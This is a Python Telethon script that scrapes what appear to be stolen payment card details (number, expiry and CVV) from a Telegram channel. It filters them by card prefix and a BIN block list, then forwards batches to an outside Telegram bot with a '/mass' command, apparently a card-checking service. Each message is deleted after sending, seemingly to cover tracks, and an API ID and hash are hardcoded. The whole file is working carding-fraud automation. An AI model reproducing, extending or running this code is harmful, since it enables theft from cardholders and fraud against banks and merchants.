import os
import asyncio
import hashlib
import re
from telethon import TelegramClient, events
from telethon.sessions import StringSession
from telethon.errors import FloodWaitError

API_ID = int(os.environ.get("API_ID", 34783446))
API_HASH = os.environ.get("API_HASH", "c1da051b38797498a32805f762c36bd3")
STRING_SESSION = os.environ.get("STRING_SESSION", "")
SOURCE_CHANNEL = int(os.environ.get("SOURCE_CHANNEL", -1002402900208))
TARGET_BOT = os.environ.get("TARGET_BOT", "@azusv1bot")

DELETE_DELAY = int(os.environ.get("DELETE_DELAY", 60))
GAP_DELAY = int(os.environ.get("GAP_DELAY", 60))
BATCH_SIZE = int(os.environ.get("BATCH_SIZE", 10))

BLOCK_BINS = {
    "440066", "453201", "497171", "431195", "411146", "525849", "453924",
    "492913", "454638", "465865", "461785", "437401", "404924", "455600",
    "483583", "445444", "450065", "428550", "402911", "421494", "486483",
    "511796", "520976", "516921", "554042", "400843", "522401", "417363",
    "530436", "441014", "545147", "540132", "535081", "5392047", "543484",
    "559728", "457226", "466582", "485358", "592333", "528181", "431322",
    "550568", "465487", "462436", "417878", "404247", "516815", "468040",
    "532541", "457224", "539305", "430451", "521152", "489364", "554702",
    "549041", "483074", "457227", "543891", "444111", "466582", "489358",
    "408383", "419327", "412998", "554027", "412329", "440768", "401711"
}

posted = set()
dup_file = "posted_cc.txt"
if os.path.exists(dup_file):
    with open(dup_file, "r") as f:
        posted = set(line.strip() for line in f)

cc_regex = re.compile(r'(\d{16})\s*\|\s*(\d{1,2})\s*\|\s*(\d{2,4})\s*\|\s*(\d{3,4})', re.IGNORECASE)
cc_buffer = []
batch_counter = 0
lock = asyncio.Lock()

async def send_batch(client):
    global cc_buffer, batch_counter
    if len(cc_buffer) < BATCH_SIZE:
        return
    batch = cc_buffer[:BATCH_SIZE]
    cc_buffer = cc_buffer[BATCH_SIZE:]

    text = "/mass\n" + "\n".join(batch)
    try:
        async with lock:
            msg = await client.send_message(TARGET_BOT, text)
            batch_counter += 1
            print(f"✅ BATCH #{batch_counter} SENT ({len(batch)} CCs) to {TARGET_BOT}")
            await asyncio.sleep(DELETE_DELAY)
            await msg.delete()
            print(f"🗑️ Deleted after {DELETE_DELAY}s")
            await asyncio.sleep(GAP_DELAY)
            print(f"⏳ Gap {GAP_DELAY}s done")
    except FloodWaitError as e:
        print(f"⏳ FloodWait {e.seconds}s")
        await asyncio.sleep(e.seconds + 5)
    except Exception as e:
        print(f"❌ Batch send error: {e}")

async def start_cc_bot():
    if not STRING_SESSION:
        print("⚠️ STRING_SESSION missing, CC bot skip.")
        return None

    client = TelegramClient(StringSession(STRING_SESSION), API_ID, API_HASH)

    @client.on(events.NewMessage(chats=SOURCE_CHANNEL))
    async def handler(event):
        global cc_buffer
        if not event.text:
            return
        matches = cc_regex.findall(event.text)
        if not matches:
            return
        print(f"📥 Message received, {len(matches)} CC(s) found")
        for match in matches:
            if len(match) >= 4:
                card_number, month, year, cvv = [m.strip() for m in match[:4]]
                prefix6 = card_number[:6]
                if not card_number.startswith('4'):
                    continue
                if prefix6 in BLOCK_BINS:
                    continue
                card_hash = hashlib.md5(card_number.encode()).hexdigest()
                if card_hash in posted:
                    continue
                posted.add(card_hash)
                with open(dup_file, "a") as f:
                    f.write(card_hash + "\n")
                cc_buffer.append(f"{card_number}|{month}|{year}|{cvv}")
                print(f"📦 Buffered: {card_number[:6]}*** | Buffer: {len(cc_buffer)}/{BATCH_SIZE}")
                if len(cc_buffer) >= BATCH_SIZE:
                    await send_batch(client)

    await client.start()
    print("✅ CC Bot (Telethon) started!")
    return client
